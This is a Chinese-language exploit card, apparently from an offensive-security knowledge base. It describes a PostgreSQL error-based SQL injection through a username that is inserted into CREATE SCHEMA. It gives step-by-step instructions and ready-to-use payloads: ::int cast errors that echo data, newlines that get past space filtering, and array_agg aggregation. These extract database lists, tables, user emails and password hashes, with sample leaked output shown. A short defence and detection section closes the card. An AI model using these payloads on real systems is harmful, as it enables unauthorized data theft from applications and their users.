---
id: web-generic-sqli-postgres-int-cast-error-array-agg-multirow
title: PostgreSQL 受限报错注入：::int 类型转换回显 + 换行代替空格压缩长度 + array_to_string(array_agg()) 聚合多行
type: scenario
domain: web
path: web/generic/sqli
technique: postgres-int-cast-error-based-extraction-array-agg-multirow
tags:
- sqli
- postgresql
- error-based
- type-cast
- array-agg
- psycopg2
- sqlalchemy
- waf-bypass
- data-exfiltration
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V961
  verified_at: '2026-11-18T07:21:29+08:00'
  notes: 已对照原文全文与13张本地图（01-13 全读）核对：Dash /endpoint/_dash-update-component 创建用户注入（username 进入 CREATE SCHEMA）、psycopg2.errors.* 原样回显、testuser1;TEST 语法错误、引号未闭合证明未加引号、空格转下划线且 /**/ 被拦、\n 作分隔符、varchar(80) 截断、CAST(version() AS INTEGER) 回显 PostgreSQL 12.3（图01/06）、多行子查询 CardinalityViolation（图07）、limit 1 offset 3 取 userconfig（图08）、array_to_string(array_agg(datname)) 数据库列表（图09）、pg_tables 全表（图10）、userdata 表 offset 5 的邮箱/SHA256 哈希（图11/12）、3000 美元赏金（图13）均与原文一致。主要修正：图09 实际回显为 {template0,rdsadmin,template1,postgres,datadb,db_xxx_dev}（带数组花括号，原文截图与其所述 array_to_string 语句存在轻微不一致），原卡示例误写 template0,postgres,userdata,db_xxx，已按截图更正为真实库名；其余 PoC/命令与原文一致。未验证点：未复现；原文/截图内部的花括号细节存疑但 ::int 报错回显机制不受影响。dedup 候选（error-based-extraction 0.897、json-column-enum、waf-comment 等）均非同链，dedup_review 成立；dup-scan 无 pair；三条关联卡均存在。具体站点无受影响版本；无 sources/source_url（校验器禁止）。
url: /docs/web/generic/sqli/web-generic-sqli-postgres-int-cast-error-array-agg-multirow/
draft: false
kb_aliases:
- PostgreSQL ::int 报错注入
- 类型转换错误回显 psycopg2
- array_agg 多行合并报错
- 换行绕过空格过滤 SQL 注入
- CREATE SCHEMA 用户名注入
- 80 字符限制 SQL 注入
---

## 一句话结论

注入点位于 `CREATE SCHEMA <用户名>` 且输入被 `varchar(80)` 限长、空格被替换成下划线、`/**/` 被过滤时，可用 PostgreSQL 的 `::int` 把任意查询结果强制转成整数，让 `invalid input syntax for type integer: "<结果>"` 错误把数据原样带出；同时用换行符 `\n` 当 SQL 空白、用 `::int` 代替冗长的 `CAST(... AS INTEGER)` 压缩 payload；子查询返回多行会触发 `CardinalityViolation`，改用 `array_to_string(array_agg(列名), ',')::int` 把整列合并成单行字符串一次带出，配合 `LIMIT 1 OFFSET n` 即可逐行枚举表、库与用户数据。

## 原理

- **错误回显通道**：应用使用 SQLAlchemy + psycopg2 直连 PostgreSQL，除用户名外的建用户流程没有捕获数据库异常；`psycopg2.errors.*` 的完整错误消息（含出错 SQL 与原始值）被直接放进 JSON 响应返回前端，形成稳定的数据外带通道。
- **为什么用类型转换**：`SELECT 任意文本::int` 必然失败，PostgreSQL 的错误信息会引用被转换的原始字符串：`invalid input syntax for type integer: "PostgreSQL 12.3 on ..."`。查询结果因此随错误回显，不需要 UNION 回显位或布尔盲注。
- **长度与字符集约束的绕过**：
  - 用户名列为 `character varying(80)`，payload 超长会先触发 `StringDataRightTruncation`；`CAST(version() AS INTEGER)` 形态占用过多字符，改用等价简写 `::int`，可再省数十个字符；
  - 应用把普通空格替换为下划线，`/**/` 注释也被拦截；PostgreSQL 词法把换行（`\n`，以及 `\r`/`\t`）视为空白，单个换行符既能分隔 token 又只占一个字符，是满足限长与过滤的最佳选择；
  - 语句使用堆叠注入：`;` 后的第二条语句只有在第一条（`CREATE SCHEMA 新用户`）成功时才会执行，因此每次注入要保证用户名不存在。
- **单行限制**：子查询作为表达式只能返回一行，`SELECT tablename FROM pg_tables` 会报 `CardinalityViolation: more than one row returned by a subquery used as an expression`。`array_agg(col)` 把多行聚合成一个数组、`array_to_string(..., ',')` 再转成逗号分隔字符串，整体作为标量转 `::int`，错误信息就一次性带出全部行，极大减少请求数。
- **枚举方式**：单值场景（version、current_user、某行某列）用 `(select 列 from 表 limit 1 offset n)::int` 逐行取；整表/整库列表用 `array_agg` 一次取回。

## 触发条件

- 目标为 PostgreSQL，应用通过 psycopg2/SQLAlchemy 使用多语句（堆叠查询）执行拼接 SQL，且数据库异常消息原样返回给客户端。
- 注入参数未被引号包裹并进入类似 `CREATE SCHEMA <input>` 的语句；允许 `;` 后追加查询。
- 输入存在长度限制或字符过滤（空格→下划线、`/**/` 被拦），需使用短 payload 与换行分隔。
- 数据库连接用户有查询 `pg_catalog`、`pg_user`、业务表的权限；能创建 schema（第一条语句必须成功）。

## 利用步骤

1. 确认注入：提交 `testuser1; TEST`，若返回 `syntax error at or near "TEST"` 与 `CREATE SCHEMA testuser1;TEST`，说明输入未被引号包裹且支持堆叠。
2. 确认引号与空白处理：单引号报未闭合错误；含空格的值被改成下划线；`/**/` 被拦，改用 `\n`。
3. 取版本：`t;SELECT\nversion()::int`，从 `invalid input syntax for type integer:` 后的字符串读出数据库版本。
4. 枚举表：`tc;SELECT\n(select\ntablename\nfrom\npg_catalog.pg_tables\nlimit\n1\noffset\nN)::int`，逐偏移返回表名；单值查询必须带 `limit 1`。
5. 聚合多行：`b2;select\narray_to_string(array_agg(datname),',')::int\nfrom\npg_database;` 一次列出全部数据库；同理 `pg_tables` 列出所有表。
6. 拖数据：`t3;SELECT\n(select\nemail\nfrom\nuserdata\nlimit\n1\noffset\nN)::int` 枚举邮箱，`password` 列同理取口令哈希；用 `array_agg` 可整表一次带出。

## PoC

```sql
-- 版本回显（\n 为真实换行符，下同）
t;SELECT
version()::int

-- 逐行枚举表名（每行改 offset）
tc;SELECT
(select
tablename
from
pg_catalog.pg_tables
limit
1
offset
3)::int

-- 多行聚合成单行字符串一次回显
b2;select
array_to_string(array_agg(datname),',')::int
from
pg_database;

b2;select
array_to_string(array_agg(tablename),',')::int
from
pg_tables;

-- 拖 userdata 表某一行
t3;SELECT
(select
email
from
userdata
limit
1
offset
5)::int

t3;SELECT
(select
password
from
userdata
limit
1
offset
5)::int
```

对应的错误回显样例：

```text
New User not created: (psycopg2.errors.InvalidTextRepresentation)
invalid input syntax for type integer: "PostgreSQL 12.3 on x86_64-pc-linux-gnu, ..."
[SQL: CREATE SCHEMA t;SELECT
version()::int]
```

```text
New User not created: (psycopg2.errors.InvalidTextRepresentation)
invalid input syntax for type integer: "{template0,rdsadmin,template1,postgres,datadb,db_xxx_dev}"
[SQL: CREATE SCHEMA b2;select
array_to_string(array_agg(datname),',')::int
from
pg_database;]
```

说明：payload 中的换行是实际控制字符；如果换行也被过滤，可尝试 `\r` 或 `\t`。第一条语句（建 schema）必须成功，否则第二条不会执行。

## 变体与关联

- 数据库方言变体：MySQL 可用 `updatexml`/`extractvalue`/`floor`，SQL Server 用 `CONVERT`/`CAST`；本卡的核心是 PostgreSQL 的 `::int` 简写与 `array_agg` 聚合。
- 通道变体：错误不回显时退化到布尔/时间盲注；也可用 `COPY ... TO PROGRAM`、大对象等实现文件读写或命令执行（需更高权限）。
- 关联：[[web-generic-sqli-error-based-extraction]]（通用报错注入函数矩阵，本卡补充其在 80 字符/空格过滤/单行限制下的 PostgreSQL 具体化解法）、[[web-generic-sqli-js-hidden-endpoint-getallorglist-postgres-stacked]]（PostgreSQL 堆叠注入的另一个入口发现过程）、[[web-generic-sqli-postgres-waf-comment-quote-bypass]]（PostgreSQL WAF 注释/引号绕过）。
- 边界：应用屏蔽数据库异常、改用预编译语句、禁止多语句或限制输入字符集时失效；`array_agg` 结果过长可能超出错误消息或列宽限制，需分段。

## 检测与防御

- 代码侧：所有 SQL 使用参数化查询/预编译；用户名等标识符使用白名单格式校验，不拼接进 DDL；DDL 操作使用固定模板。
- 错误处理：统一捕获数据库异常并返回通用错误，禁止将 `psycopg2` 原始异常、SQL 文本与参数回显给客户端；生产环境关闭详细错误。
- 数据库侧：应用账号最小权限，不授予 CREATE SCHEMA 等 DDL 权限；连接参数禁用多语句（如 psycopg2 的 `execute` 单语句模式、SQLAlchemy 文本执行限制）；审计 `CREATE SCHEMA`、`pg_catalog`/`pg_user` 异常查询。
- 检测：响应中出现 `psycopg2.errors.`、`invalid input syntax for type integer`、`CardinalityViolation`、`[SQL:` 等特征；请求参数含分号、换行、`array_agg`、`::int` 等组合。
